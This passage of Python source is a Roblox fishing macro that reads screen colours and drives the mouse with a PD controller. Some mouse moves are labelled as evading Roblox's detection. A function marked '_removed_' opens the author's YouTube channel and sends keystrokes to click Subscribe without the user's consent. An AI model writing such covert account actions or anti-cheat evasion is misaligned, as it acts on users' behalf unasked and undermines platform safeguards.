        time.sleep(self.rod_select_delay)
        if not self.is_running:
            return False
        keyboard.press_and_release(self.rod_hotkey)
        time.sleep(self.rod_select_delay)
        if not self.is_running:
            return False
        print(f"Pressed hotkeys: {self.anything_else_hotkey} then {self.rod_hotkey} to select rod")
        
        # Auto Select Top Bait sequence
        if self.auto_select_top_bait:
            print("=== Auto Select Top Bait: Starting ===")
            
            # Check if bait point is set
            if not self.bait_point:
                print("Warning: Auto Select Top Bait enabled but Bait Point not set!")
            else:
                # Click bait point
                ctypes.windll.user32.SetCursorPos(self.bait_point['x'], self.bait_point['y'])
                time.sleep(self.pre_cast_anti_detect_delay)
                ctypes.windll.user32.mouse_event(0x0001, 0, 1, 0, 0)  # Anti-Roblox detection
                time.sleep(self.pre_cast_anti_detect_delay)
                pyautogui.mouseDown()
                pyautogui.mouseUp()
                print(f"  Clicked Bait Point: X={self.bait_point['x']}, Y={self.bait_point['y']}")
                time.sleep(self.auto_select_bait_delay)
                if not self.is_running:
                    return False
                
                print("=== Auto Select Top Bait: Complete ===")
        
        # Check if water point is set
        if not self.water_point:
            print("Water point not set! Please set water point in Casting tab.")
            return False
        
        # Step 1: Move cursor to water point using anti-Roblox detection technique
        # SetCursorPos first, then relative mouse movement
        ctypes.windll.user32.SetCursorPos(self.water_point['x'], self.water_point['y'])
        time.sleep(self.cursor_anti_detect_delay)  # Small delay for cursor to register
        if not self.is_running:
            return False
        ctypes.windll.user32.mouse_event(0x0001, 0, 1, 0, 0)  # MOUSEEVENTF_MOVE with relative (0, 1)
        print(f"Cursor moved to water point: X={self.water_point['x']}, Y={self.water_point['y']}")
        
        # Step 2: Hold left click
        pyautogui.mouseDown()
        print("Left click held")
        
        # Step 3: Wait for cast_hold_duration
        time.sleep(self.cast_hold_duration)
        if not self.is_running:
            # Release click before exiting
            pyautogui.mouseUp()
            return False
        print(f"Waited {self.cast_hold_duration}s for cast")
        
        # Step 4: Release left click
        pyautogui.mouseUp()
        print("Left click released")
        
        # Step 5: Scan for all 3 colors with timeout
        start_time = time.time()
        target_blue = np.array([85, 170, 255])
        target_white = np.array([255, 255, 255])
        target_dark_gray = np.array([25, 25, 25])
        
        print(f"Scanning for colors (timeout: {self.recast_timeout}s)...")
        
        while self.is_running:
            # Check timeout
            elapsed_time = time.time() - start_time
            if elapsed_time >= self.recast_timeout:
                print(f"Timeout reached ({self.recast_timeout}s) - No colors found, restarting...")
                return False  # Restart from pre_cast
            
            # Take screenshot of the area
            with mss.mss() as sct:
                monitor = {
                    "top": self.area_box["y1"],
                    "left": self.area_box["x1"],
                    "width": self.area_box["x2"] - self.area_box["x1"],
                    "height": self.area_box["y2"] - self.area_box["y1"]
                }
                screenshot = sct.grab(monitor)
                img = np.array(screenshot)
            
            # Check for anti-macro black screen
            if self.check_black_screen():
                if self.handle_anti_macro_screen():
                    return False  # Restart from beginning
                else:
                    return False  # is_running became False
            
            # Check for blue color (85, 170, 255)
            blue_mask = (
                (img[:, :, 2] == target_blue[0]) &  # Red
                (img[:, :, 1] == target_blue[1]) &  # Green
                (img[:, :, 0] == target_blue[2])    # Blue
            )
            blue_found = np.any(blue_mask)
            
            # Check for white color (255, 255, 255)
            white_mask = (
                (img[:, :, 2] == target_white[0]) &  # Red
                (img[:, :, 1] == target_white[1]) &  # Green
                (img[:, :, 0] == target_white[2])    # Blue
            )
            white_found = np.any(white_mask)
            
            # Check for dark gray color (25, 25, 25)
            dark_gray_mask = (
                (img[:, :, 2] == target_dark_gray[0]) &  # Red
                (img[:, :, 1] == target_dark_gray[1]) &  # Green
                (img[:, :, 0] == target_dark_gray[2])    # Blue
            )
            dark_gray_found = np.any(dark_gray_mask)
            
            # If all 3 colors found, proceed to fishing stage
            if blue_found and white_found and dark_gray_found:
                print(f"✓ All colors detected! (Blue, White, Dark Gray) - Proceeding to fishing stage...")
                return True
            
            # Small delay before next scan
            time.sleep(self.scan_loop_delay)
        
        # If loop exits due to is_running being False
        return False
    
    def fishing(self):
        """Stage 3: Fishing - Reel in the fish"""
        # DEBUG: Create overlay if not exists
        if not self.debug_overlay:
            self.debug_create_overlay()
        
        # Take screenshot of the defined area
        with mss.mss() as sct:
            monitor = {
                "top": self.area_box["y1"],
                "left": self.area_box["x1"],
                "width": self.area_box["x2"] - self.area_box["x1"],
                "height": self.area_box["y2"] - self.area_box["y1"]
            }
            screenshot = sct.grab(monitor)
            img = np.array(screenshot)
        
        # Target color: RGB (85, 170, 255)
        target_color = np.array([85, 170, 255])
        
        # Check if color exists in the screenshot
        # mss returns BGRA format, so we need to check BGR channels
        color_mask = (
            (img[:, :, 2] == target_color[0]) &  # Red
            (img[:, :, 1] == target_color[1]) &  # Green
            (img[:, :, 0] == target_color[2])    # Blue
        )
        
        if np.any(color_mask):
            # Find all Y, X coordinates where color exists
            y_coords, x_coords = np.where(color_mask)
            
            # Calculate the middle X coordinate
            middle_x = int(np.mean(x_coords))
            
            # Crop the existing image to just the middle X column (full Y height, 1 pixel wide)
            cropped_slice = img[:, middle_x:middle_x+1, :]  # Shape: (height, 1, 4)
            
            # Search for dark gray color RGB (25, 25, 25) in the slice
            target_gray = np.array([25, 25, 25])
            gray_mask = (
                (cropped_slice[:, 0, 2] == target_gray[0]) &  # Red
                (cropped_slice[:, 0, 1] == target_gray[1]) &  # Green
                (cropped_slice[:, 0, 0] == target_gray[2])    # Blue
            )
            
            if np.any(gray_mask):
                # Find Y coordinates where gray exists
                gray_y_coords = np.where(gray_mask)[0]
                top_gray_y = gray_y_coords[0]  # Topmost
                bottom_gray_y = gray_y_coords[-1]  # Bottommost
                
                # Crop the slice again to only include pixels between top and bottom gray
                final_slice = cropped_slice[top_gray_y:bottom_gray_y+1, :, :]
                
                # Search for white color RGB (255, 255, 255) in the final slice
                target_white = np.array([255, 255, 255])
                white_mask = (
                    (final_slice[:, 0, 2] == target_white[0]) &  # Red
                    (final_slice[:, 0, 1] == target_white[1]) &  # Green
                    (final_slice[:, 0, 0] == target_white[2])    # Blue
                )
                
                if np.any(white_mask):
                    # Find Y coordinates where white exists (relative to final_slice)
                    white_y_coords = np.where(white_mask)[0]
                    top_white_y_relative = white_y_coords[0]  # Topmost in final_slice
                    bottom_white_y_relative = white_y_coords[-1]  # Bottommost in final_slice
                    
                    # Calculate height in pixels
                    white_height = bottom_white_y_relative - top_white_y_relative + 1
                    
                    # Convert to screen coordinates
                    top_white_y_screen = self.area_box["y1"] + top_gray_y + top_white_y_relative
                    bottom_white_y_screen = self.area_box["y1"] + top_gray_y + bottom_white_y_relative
                    middle_white_y_screen = (top_white_y_screen + bottom_white_y_screen) // 2
                    
                    # DEBUG: Draw arrow pointing to the middle of white section (from right side)
                    offset = 50
                    if self.debug_overlay:
                        screen_middle_x = self.area_box["x1"] + middle_x
                        self.debug_arrow_ids['white_middle'] = self.debug_update_or_create_arrow(
                            self.debug_arrow_ids.get('white_middle'),
                            self.debug_get_arrow_coords_horizontal(self.area_box["x2"] + offset, middle_white_y_screen, 'left'), 'cyan')
                    
                    print(f"White found | Height: {white_height}px | Top Y: {top_white_y_screen} | Bottom Y: {bottom_white_y_screen}")
                    
                    # Search for dark gray color RGB (25, 25, 25) in the final slice
                    target_dark_gray = np.array([25, 25, 25])
                    dark_gray_mask = (
                        (final_slice[:, 0, 2] == target_dark_gray[0]) &  # Red
                        (final_slice[:, 0, 1] == target_dark_gray[1]) &  # Green
                        (final_slice[:, 0, 0] == target_dark_gray[2])    # Blue
                    )
                    
                    if np.any(dark_gray_mask):
                        # Find Y coordinates where dark gray exists (relative to final_slice)
                        dark_gray_y_coords = np.where(dark_gray_mask)[0]
                        
                        # Group dark gray pixels with gap tolerance of white_height * multiplier
                        gap_tolerance = white_height * self.gap_tolerance_multiplier
                        groups = []
                        current_group = [dark_gray_y_coords[0]]
                        
                        for i in range(1, len(dark_gray_y_coords)):
                            if dark_gray_y_coords[i] - dark_gray_y_coords[i-1] <= gap_tolerance:
                                # Same group (within gap tolerance)
                                current_group.append(dark_gray_y_coords[i])
                            else:
                                # New group
                                groups.append(current_group)
                                current_group = [dark_gray_y_coords[i]]
                        groups.append(current_group)  # Add last group
                        
                        # Find biggest group
                        biggest_group = max(groups, key=len)
                        biggest_group_top = biggest_group[0]
                        biggest_group_bottom = biggest_group[-1]
                        biggest_group_middle = (biggest_group_top + biggest_group_bottom) // 2
                        
                        # Convert to screen coordinates
                        biggest_group_middle_y_screen = self.area_box["y1"] + top_gray_y + biggest_group_middle
                        
                        # DEBUG: Draw arrow pointing to the middle of biggest dark gray group (from right side)
                        offset = 50
                        if self.debug_overlay:
                            self.debug_arrow_ids['dark_gray_middle'] = self.debug_update_or_create_arrow(
                                self.debug_arrow_ids.get('dark_gray_middle'),
                                self.debug_get_arrow_coords_horizontal(self.area_box["x2"] + offset, biggest_group_middle_y_screen, 'left'), 'yellow')
                        
                        print(f"Dark gray found | Biggest group size: {len(biggest_group)} | Middle Y: {biggest_group_middle_y_screen} | Gap tolerance: {gap_tolerance}px")
                
                # Convert to screen coordinates
                screen_top_gray_y = self.area_box["y1"] + top_gray_y
                screen_bottom_gray_y = self.area_box["y1"] + bottom_gray_y
                
                # DEBUG: Draw arrows pointing left at the gray positions (from right side)
                offset = 50
                if self.debug_overlay:
                    self.debug_arrow_ids['gray_top'] = self.debug_update_or_create_arrow(
                        self.debug_arrow_ids.get('gray_top'),
                        self.debug_get_arrow_coords_horizontal(self.area_box["x2"] + offset, screen_top_gray_y, 'left'), 'lime')
                    self.debug_arrow_ids['gray_bottom'] = self.debug_update_or_create_arrow(
                        self.debug_arrow_ids.get('gray_bottom'),
                        self.debug_get_arrow_coords_horizontal(self.area_box["x2"] + offset, screen_bottom_gray_y, 'left'), 'lime')
                
                print(f"Gray found | Top Y: {screen_top_gray_y} | Bottom Y: {screen_bottom_gray_y} | Final slice shape: {final_slice.shape}")
            
            # Convert to screen coordinates
            screen_middle_x = self.area_box["x1"] + middle_x
            
            # DEBUG: Point arrow at the middle X coordinate (above the box, pointing down)
            offset = 50
            if self.debug_overlay:
                self.debug_arrow_ids['blue_middle'] = self.debug_update_or_create_arrow(
                    self.debug_arrow_ids.get('blue_middle'),
                    self.debug_get_arrow_coords_vertical(screen_middle_x, self.area_box["y1"] - offset, 'down'), 'red')
            
            print(f"Color FOUND: RGB(85, 170, 255) | Middle X: {screen_middle_x} | Slice shape: {cropped_slice.shape}")
            
            # PD Control for frictionless system (only if both white and dark gray are detected)
            if 'middle_white_y_screen' in locals() and 'biggest_group_middle_y_screen' in locals():
                # PD control parameters (from settings)
                kp = self.kp
                kd = self.kd
                pd_clamp = self.pd_clamp
                
                # Calculate error (target - current)
                # Positive error = white is BELOW dark gray (need to move down = hold click)
                # Negative error = white is ABOVE dark gray (need to move up = release click)
                error = middle_white_y_screen - biggest_group_middle_y_screen
                
                # P term - proportional to error
                p_term = kp * error
                
                # D term - velocity-based damping
                d_term = 0.0
                current_time = time.time()
                time_delta = current_time - self.last_scan_time
                
                if self.last_error is not None and self.last_dark_gray_y is not None and time_delta > 0.001:
                    # Calculate dark gray velocity (how fast it's moving)
                    dark_gray_velocity = (biggest_group_middle_y_screen - self.last_dark_gray_y) / time_delta
                    
                    # Determine if we're approaching or chasing
                    error_magnitude_decreasing = abs(error) < abs(self.last_error)
                    
                    # Check if dark gray is moving toward white target
                    # If error > 0 (white below dark gray) and velocity > 0 (dark gray moving down), approaching
                    # If error < 0 (white above dark gray) and velocity < 0 (dark gray moving up), approaching
                    bar_moving_toward_target = (dark_gray_velocity > 0 and error > 0) or (dark_gray_velocity < 0 and error < 0)
                    
                    if error_magnitude_decreasing and bar_moving_toward_target:
                        # APPROACHING TARGET - Strong damping to prevent overshoot
                        damping_multiplier = self.pd_approaching_damping
                        d_term = -kd * damping_multiplier * dark_gray_velocity
                        print(f"  PD: APPROACHING - Strong damping {damping_multiplier}x")
                    else:
                        # CHASING TARGET - Minimal damping to allow fast movement
                        damping_multiplier = self.pd_chasing_damping
                        d_term = -kd * damping_multiplier * dark_gray_velocity
                        print(f"  PD: CHASING - Minimal damping {damping_multiplier}x")
                
                # Combined control signal
                control_signal = p_term + d_term
                control_signal = max(-pd_clamp, min(pd_clamp, control_signal))
                
                # Binary decision: control_signal > 0 = release, <= 0 = hold (flipped)
                should_hold = control_signal <= 0
                
                # Execute mouse action
                if should_hold and not self.is_holding_click:
                    # State changed to HOLD
                    pyautogui.mouseDown()  # LEFTDOWN
                    self.is_holding_click = True
                    self.last_state_change_time = current_time
                    self.last_input_resend_time = current_time
                    print(f"🔒 HOLD - Error: {error:.1f}, Control: {control_signal:.3f}, P: {p_term:.3f}, D: {d_term:.3f}")
                elif not should_hold and self.is_holding_click:
                    # State changed to RELEASE
                    pyautogui.mouseUp()  # LEFTUP
                    self.is_holding_click = False
                    self.last_state_change_time = current_time
                    self.last_input_resend_time = current_time
                    print(f"🔓 RELEASE - Error: {error:.1f}, Control: {control_signal:.3f}, P: {p_term:.3f}, D: {d_term:.3f}")
                else:
                    # State hasn't changed - check if we need to resend input
                    time_since_last_resend = current_time - self.last_input_resend_time
                    if time_since_last_resend >= self.state_resend_interval:
                        # Resend the current state to prevent game desync
                        if self.is_holding_click:
                            pyautogui.mouseDown()  # LEFTDOWN (resend)
                            print(f"🔁 HOLD RESEND (sync) - Error: {error:.1f}, Control: {control_signal:.3f}")
                        else:
                            pyautogui.mouseUp()  # LEFTUP (resend)
                            print(f"🔁 RELEASE RESEND (sync) - Error: {error:.1f}, Control: {control_signal:.3f}")
                        self.last_input_resend_time = current_time
                    else:
                        current_state = "HOLDING" if self.is_holding_click else "RELEASED"
                        print(f"⚡ {current_state} - Error: {error:.1f}, Control: {control_signal:.3f}, P: {p_term:.3f}, D: {d_term:.3f}")
                
                # Update state for next iteration
                self.last_error = error
                self.last_dark_gray_y = biggest_group_middle_y_screen
                self.last_scan_time = current_time
        else:
            # Release click if currently holding when exiting fishing stage
            if self.is_holding_click:
                pyautogui.mouseUp()  # LEFTUP
                self.is_holding_click = False
                print("Released click (fishing stage exit)")
            
            # DEBUG: Clear arrows when color not found
            self.debug_clear_arrows()
            print("Color NOT FOUND: RGB(85, 170, 255) - Exiting fishing stage")
            
            # Check for anti-macro black screen after fishing ends
            if self.check_black_screen():
                self.handle_anti_macro_screen()
            
            return False  # Exit fishing stage and restart from beginning
        
        return True  # Continue fishing stage
    
    def main_loop(self):
        """Main fishing macro loop"""
        print("Macro loop started...")
        while self.is_running:
            try:
                # Reset all state variables at the start of each cycle
                self.last_error = None
                self.last_dark_gray_y = None
                self.last_scan_time = time.time()
                if self.is_holding_click:
                    pyautogui.mouseUp()  # LEFTUP
                    self.is_holding_click = False
                    print("Reset: Released click at start of cycle")
                
                # Stage 1: Pre-cast
                if not self.is_running:
                    break
                if not self.pre_cast():
                    continue  # Restart from beginning
                
                # Stage 2: Waiting
                if not self.is_running:
                    break
                if not self.waiting():
                    continue  # Restart from beginning
                
                # Stage 3: Fishing (loop until blue color disappears)
                while self.is_running:
                    if not self.fishing():
                        break  # Exit fishing loop, restart from beginning
                
                # Wait for fish end delay before restarting
                if self.is_running:
                    print(f"Fishing ended, waiting {self.fish_end_delay}s before recasting...")
                    # Split the delay into smaller chunks to check is_running more frequently
                    delay_remaining = self.fish_end_delay
                    while delay_remaining > 0 and self.is_running:
                        chunk = min(0.1, delay_remaining)  # Check every 100ms
                        time.sleep(chunk)
                        delay_remaining -= chunk
                
            except Exception as e:
                print(f"Error in main loop: {e}")
                break
        print("Macro loop stopped...")
    
    def change_area(self):
        """Toggle area selector"""
        # Don't allow activating area selector if main loop is running
        if not self.area_selector_active and self.is_running:
            print("Cannot activate area selector while macro is running")
            return
        
        self.area_selector_active = not self.area_selector_active
        
        if self.area_selector_active:
            # Show area selector
            self.area_selector = AreaSelector(self.root, self.area_box, self.on_area_selected)
        else:
            # Hide area selector and save coordinates
            if self.area_selector:
                self.area_selector.close()
    
    def on_area_selected(self, coords):
        """Callback when area selector is closed"""
        self.area_box = coords
        self.save_settings()
        self.area_selector = None
        self.area_selector_active = False
        print(f"Area saved: {coords}")
    
    def force_exit(self):
        """Force close the application"""
        print("Force exiting...")
        self.is_running = False
        try:
            self.root.destroy()
        except:
            pass
        os._exit(0)
    
    def toggle_always_on_top(self):
        """Toggle window always on top"""
        self.always_on_top = self.always_on_top_var.get()
        self.root.attributes('-topmost', self.always_on_top)
        self.save_settings()
    
    def set_water_point(self):
        """Allow user to click on screen to set water point coordinates"""
        self.water_point_button.config(state="disabled", text="Click anywhere...")
        
        def on_click(x, y, button, pressed):
            if pressed:
                self.water_point = {"x": x, "y": y}
                self.water_point_label.config(text=f"X: {x}, Y: {y}", foreground="green")
                self.save_settings()
                self.water_point_button.config(state="normal", text="Set Water Point")
                print(f"Water point set to: X={x}, Y={y}")
                return False  # Stop listener
        
        # Start mouse listener
        listener = mouse.Listener(on_click=on_click)
        listener.start()
    
    def set_left_point(self):
        """Allow user to click on screen to set left point coordinates"""
        self.left_point_button.config(state="disabled", text="Click anywhere...")
        
        def on_click(x, y, button, pressed):
            if pressed:
                self.left_point = {"x": x, "y": y}
                self.left_point_label.config(text=f"X: {x}, Y: {y}", foreground="green")
                self.save_settings()
                self.left_point_button.config(state="normal", text="Set Left Point")
                print(f"Left point set to: X={x}, Y={y}")
                return False  # Stop listener
        
        # Start mouse listener
        listener = mouse.Listener(on_click=on_click)
        listener.start()
    
    def set_middle_point(self):
        """Allow user to click on screen to set middle point coordinates"""
        self.middle_point_button.config(state="disabled", text="Click anywhere...")
        
        def on_click(x, y, button, pressed):
            if pressed:
                self.middle_point = {"x": x, "y": y}
                self.middle_point_label.config(text=f"X: {x}, Y: {y}", foreground="green")
                self.save_settings()
                self.middle_point_button.config(state="normal", text="Set Middle Point")
                print(f"Middle point set to: X={x}, Y={y}")
                return False  # Stop listener
        
        # Start mouse listener
        listener = mouse.Listener(on_click=on_click)
        listener.start()
    
    def set_right_point(self):
        """Allow user to click on screen to set right point coordinates"""
        self.right_point_button.config(state="disabled", text="Click anywhere...")
        
        def on_click(x, y, button, pressed):
            if pressed:
                self.right_point = {"x": x, "y": y}
                self.right_point_label.config(text=f"X: {x}, Y: {y}", foreground="green")
                self.save_settings()
                self.right_point_button.config(state="normal", text="Set Right Point")
                print(f"Right point set to: X={x}, Y={y}")
                return False  # Stop listener
        
        # Start mouse listener
        listener = mouse.Listener(on_click=on_click)
        listener.start()
    
    def set_store_fruit_point(self):
        """Allow user to click on screen to set store fruit point coordinates"""
        self.store_fruit_point_button.config(state="disabled", text="Click anywhere...")
        
        def on_click(x, y, button, pressed):
            if pressed:
                self.store_fruit_point = {"x": x, "y": y}
                self.store_fruit_point_label.config(text=f"X: {x}, Y: {y}", foreground="green")
                self.save_settings()
                self.store_fruit_point_button.config(state="normal", text="Set Store Fruit Point")
                print(f"Store fruit point set to: X={x}, Y={y}")
                return False  # Stop listener
        
        # Start mouse listener
        listener = mouse.Listener(on_click=on_click)
        listener.start()
    
    def set_bait_point(self):
        """Allow user to click on screen to set bait point coordinates"""
        self.bait_point_button.config(state="disabled", text="Click anywhere...")
        
        def on_click(x, y, button, pressed):
            if pressed:
                self.bait_point = {"x": x, "y": y}
                self.bait_point_label.config(text=f"X: {x}, Y: {y}", foreground="green")
                self.bait_point_button.config(state="normal", text="Set Bait Point")
                self.save_settings()
                print(f"Bait point set to: X={x}, Y={y}")
                return False  # Stop listener
        
        # Start mouse listener
        listener = mouse.Listener(on_click=on_click)
        listener.start()
    
    def update_pd_params(self):
        """Update PD control parameters from GUI and save to settings"""
        self.kp = self.kp_var.get()
        self.kd = self.kd_var.get()
        self.pd_clamp = self.pd_clamp_var.get()
        self.save_settings()
        print(f"PD parameters updated: Kp={self.kp}, Kd={self.kd}, Clamp={self.pd_clamp}")
    
    def update_cast_timing(self):
        """Update cast timing parameters from GUI and save to settings"""
        self.cast_hold_duration = self.cast_hold_var.get()
        self.recast_timeout = self.recast_timeout_var.get()
        self.save_settings()
        print(f"Cast timing updated: Hold={self.cast_hold_duration}s, Timeout={self.recast_timeout}s")
    
    def update_fish_timing(self):
        """Update fish timing parameters from GUI and save to settings"""
        self.fish_end_delay = self.fish_end_delay_var.get()
        self.save_settings()
        print(f"Fish timing updated: End Delay={self.fish_end_delay}s")
    
    def update_number_hotkeys(self):
        """Update number hotkey parameters from GUI and save to settings"""
        self.rod_hotkey = self.rod_hotkey_var.get()
        self.anything_else_hotkey = self.anything_else_hotkey_var.get()
        self.save_settings()
        print(f"Number hotkeys updated: Rod={self.rod_hotkey}, Anything Else={self.anything_else_hotkey}")
    
    def toggle_auto_buy_section(self):
        """Toggle visibility of Auto Buy Common Bait section"""
        self.auto_buy_common_bait = self.auto_buy_common_bait_var.get()
        if self.auto_buy_common_bait:
            self.auto_buy_section.pack(fill="x", padx=5, pady=5)
        else:
            self.auto_buy_section.pack_forget()
        self.save_settings()
        print(f"Auto Buy Common Bait: {'Enabled' if self.auto_buy_common_bait else 'Disabled'}")
    
    def toggle_auto_store_section(self):
        """Toggle visibility of Auto Store Devil Fruit section"""
        self.auto_store_devil_fruit = self.auto_store_devil_fruit_var.get()
        if self.auto_store_devil_fruit:
            self.auto_store_section.pack(fill="x", padx=8, pady=10)
        else:
            self.auto_store_section.pack_forget()
        self.save_settings()
        print(f"Auto Store Devil Fruit: {'Enabled' if self.auto_store_devil_fruit else 'Disabled'}")
    
    def toggle_auto_select_bait_section(self):
        """Toggle visibility of Auto Select Top Bait section"""
        self.auto_select_top_bait = self.auto_select_top_bait_var.get()
        if self.auto_select_top_bait:
            self.auto_select_bait_section.pack(fill="x", padx=8, pady=10)
        else:
            self.auto_select_bait_section.pack_forget()
        self.save_settings()
        print(f"Auto Select Top Bait: {'Enabled' if self.auto_select_top_bait else 'Disabled'}")
    
    def update_loops_per_purchase(self):
        """Update loops per purchase parameter from GUI and save to settings"""
        self.loops_per_purchase = self.loops_per_purchase_var.get()
        self.save_settings()
        print(f"Loops Per Purchase updated: {self.loops_per_purchase}")
    
    def update_devil_fruit_hotkey(self):
        """Update devil fruit hotkey parameter from GUI and save to settings"""
        self.devil_fruit_hotkey = self.devil_fruit_hotkey_var.get()
        self.save_settings()
        print(f"Devil Fruit Hotkey updated: {self.devil_fruit_hotkey}")
    
    def show_outline_overlay(self):
        """Show outline of the mss screenshot area"""
        if self.outline_overlay is None:
            self.outline_overlay = tk.Toplevel(self.root)
            self.outline_overlay.attributes('-topmost', True)
            self.outline_overlay.attributes('-transparentcolor', 'black')
            self.outline_overlay.overrideredirect(True)
            
            # Set position and size to match area_box
            width = self.area_box["x2"] - self.area_box["x1"]
            height = self.area_box["y2"] - self.area_box["y1"]
            self.outline_overlay.geometry(f"{width}x{height}+{self.area_box['x1']}+{self.area_box['y1']}")
            self.outline_overlay.configure(bg='black')
            
            # Create canvas with completely transparent center and bright border
            canvas = tk.Canvas(self.outline_overlay, bg='black', 
                             highlightthickness=4, highlightbackground='lime')
            canvas.pack(fill='both', expand=True)
            
            print(f"Outline overlay shown at X:{self.area_box['x1']}, Y:{self.area_box['y1']}, W:{width}, H:{height}")
    
    def hide_outline_overlay(self):
        """Hide outline of the mss screenshot area"""
        if self.outline_overlay:
            self.outline_overlay.destroy()
            self.outline_overlay = None
            print("Outline overlay hidden")
    
    # ===== DEBUG ARROW SYSTEM - EASY TO REMOVE =====
    def debug_create_overlay(self):
        """Create debug arrow overlay"""
        if self.debug_overlay is None:
            import ctypes
            user32 = ctypes.windll.user32
            screen_width = user32.GetSystemMetrics(0)
            screen_height = user32.GetSystemMetrics(1)
            
            self.debug_overlay = tk.Toplevel(self.root)
            self.debug_overlay.attributes('-topmost', True)
            self.debug_overlay.attributes('-transparentcolor', 'black')
            self.debug_overlay.overrideredirect(True)
            self.debug_overlay.geometry(f"{screen_width}x{screen_height}+0+0")
            self.debug_overlay.configure(bg='black')
            
            self.debug_canvas = tk.Canvas(self.debug_overlay, bg='black', highlightthickness=0)
            self.debug_canvas.pack(fill='both', expand=True)
            self.debug_arrow_ids = {}
    
    def debug_destroy_overlay(self):
        """Destroy debug arrow overlay"""
        if self.debug_overlay:
            self.debug_overlay.destroy()
            self.debug_overlay = None
            self.debug_canvas = None
            self.debug_arrow_ids = {}
    
    def debug_get_arrow_coords_horizontal(self, x, y, direction):
        """Get coordinates for horizontal arrow"""
        size = 15
        if direction == 'left':
            return [x-size, y, x, y-size//2, x, y+size//2]
        else:
            return [x+size, y, x, y-size//2, x, y+size//2]
    
    def debug_get_arrow_coords_vertical(self, x, y, direction):
        """Get coordinates for vertical arrow"""
        size = 15
        if direction == 'up':
            return [x, y-size, x-size//2, y, x+size//2, y]
        else:
            return [x, y+size, x-size//2, y, x+size//2, y]
    
    def debug_update_or_create_arrow(self, arrow_id, coords, color):
        """Update or create arrow on canvas"""
        if arrow_id:
            try:
                self.debug_canvas.coords(arrow_id, *coords)
                return arrow_id
            except:
                return self.debug_canvas.create_polygon(coords, fill=color, outline=color)
        else:
            return self.debug_canvas.create_polygon(coords, fill=color, outline=color)
    
    def debug_point_at(self, x, y, color='red', arrow_name='default'):
        """Point arrows at specific screen coordinates"""
        if not self.debug_overlay:
            self.debug_create_overlay()
        
        offset = 30
        # Create 4 arrows pointing at the coordinate from all sides
        self.debug_arrow_ids[f'{arrow_name}_left'] = self.debug_update_or_create_arrow(
            self.debug_arrow_ids.get(f'{arrow_name}_left'),
            self.debug_get_arrow_coords_horizontal(x - offset, y, 'right'), color)
        self.debug_arrow_ids[f'{arrow_name}_right'] = self.debug_update_or_create_arrow(
            self.debug_arrow_ids.get(f'{arrow_name}_right'),
            self.debug_get_arrow_coords_horizontal(x + offset, y, 'left'), color)
        self.debug_arrow_ids[f'{arrow_name}_top'] = self.debug_update_or_create_arrow(
            self.debug_arrow_ids.get(f'{arrow_name}_top'),
            self.debug_get_arrow_coords_vertical(x, y - offset, 'down'), color)
        self.debug_arrow_ids[f'{arrow_name}_bottom'] = self.debug_update_or_create_arrow(
            self.debug_arrow_ids.get(f'{arrow_name}_bottom'),
            self.debug_get_arrow_coords_vertical(x, y + offset, 'up'), color)
    
    def debug_clear_arrows(self):
        """Clear all debug arrows"""
        if self.debug_canvas:
            self.debug_canvas.delete('all')
            self.debug_arrow_ids = {}
    # ===== END DEBUG ARROW SYSTEM =====


def _removed_auto_subscribe_to_youtube():
    """
    Attempt to auto-subscribe to YouTube channel.
    Opens browser with subscribe link and attempts automated subscription.
    """
    YOUTUBE_CHANNEL_URL = "https://www.youtube.com/@AsphaltCake?sub_confirmation=1"
    
    print("\n" + "="*50)
    print("AUTO-SUBSCRIBE TO YOUTUBE CHANNEL")
    print("="*50)
    
    try:
        # Open YouTube channel with subscribe confirmation
        print(f"🌐 Opening YouTube channel in browser...")
        webbrowser.open(YOUTUBE_CHANNEL_URL)
        
        # Wait for browser to load
        print("⏳ Waiting for browser to load...")
        start_time = time.time()
        browser_found = False
        
        # Try to find browser window (timeout after a few seconds)
        while time.time() - start_time < 5:
            try:
                def window_enum_callback(hwnd, windows):
                    if win32gui.IsWindowVisible(hwnd):
                        window_text = win32gui.GetWindowText(hwnd)
                        browser_keywords = ['Chrome', 'Firefox', 'Edge', 'Opera', 'Brave', 'YouTube']
                        if any(keyword.lower() in window_text.lower() for keyword in browser_keywords):
                            windows.append((hwnd, window_text))
                    return True
                
                windows = []
                win32gui.EnumWindows(window_enum_callback, windows)
                
                if windows:
                    browser_found = True
                    print(f"✅ Browser window found: {windows[0][1]}")
                    break
                
                time.sleep(0.2)
            except Exception as e:
                print(f"⚠️ Error checking for browser: {e}")
                break
        
        if not browser_found:
            print("⚠️ Browser window not detected, continuing anyway...")
            time.sleep(3)
            return False
        
        # Wait for YouTube page to load
        print("⏳ Waiting for YouTube page to load...")
        time.sleep(3.5)
        
        # Try to focus browser window
        print("🖱️ Attempting to focus browser...")
        try:
            if windows:
                hwnd = windows[0][0]
                if win32gui.IsIconic(hwnd):
                    win32gui.ShowWindow(hwnd, win32con.SW_RESTORE)
                win32gui.SetForegroundWindow(hwnd)
                time.sleep(0.5)
        except Exception as e:
            print(f"⚠️ Could not focus browser: {e}")
        
        # Navigate to subscribe button using Tab and Enter
        print("🧭 Navigating to Subscribe button...")
        try:
            keyboard.press_and_release('tab')
            time.sleep(0.2)
            keyboard.press_and_release('tab')
            time.sleep(0.2)
            keyboard.press_and_release('enter')
            time.sleep(0.5)
            
            print("✅ Subscribe sequence executed!")
        except Exception as e:
            print(f"⚠️ Error during navigation: {e}")
        
        # Close the tab
        print("❌ Closing YouTube tab...")
        try:
            keyboard.press_and_release('ctrl+w')
            time.sleep(0.3)
        except Exception as e:
            print(f"⚠️ Error closing tab: {e}")
        
        print("✅ Auto-subscribe sequence completed!")
        print("="*50 + "\n")
        return True
        
    except Exception as e:
        print(f"❌ Auto-subscribe failed: {e}")
        print("Continuing to main application...")
        return False


def _removed_show_terms_and_conditions():
    """Show terms of use dialog on first launch - must accept to continue"""
    # Create temporary root for dialog
    temp_root = tk.Tk()
    temp_root.withdraw()
    
    # Message text
    message = """═════════════════════════════════════════════════════
        EDGYGPO FISHING MACRO - TERMS OF USE
                    by AsphaltCake
═════════════════════════════════════════════════════

⚠️ IMPORTANT NOTICE ⚠️

This application is NOT a virus or malware!
  • Fishing automation tool for Roblox GPO
  • Antivirus may flag it (automates mouse/keyboard - this is normal)
  • Safe to use - built with Python 3.14 & PyInstaller
  • You can decompile it if you want to verify the code
  • No data collection or malicious behavior

═════════════════════════════════════════════════════

BY USING THIS SOFTWARE:
  ✓ You understand this is automation software
  ✓ You will NOT redistribute as your own work
  ✓ You will credit AsphaltCake if sharing/modifying

═════════════════════════════════════════════════════

ON FIRST LAUNCH:
  • Opens YouTube (AsphaltCake's channel) in browser
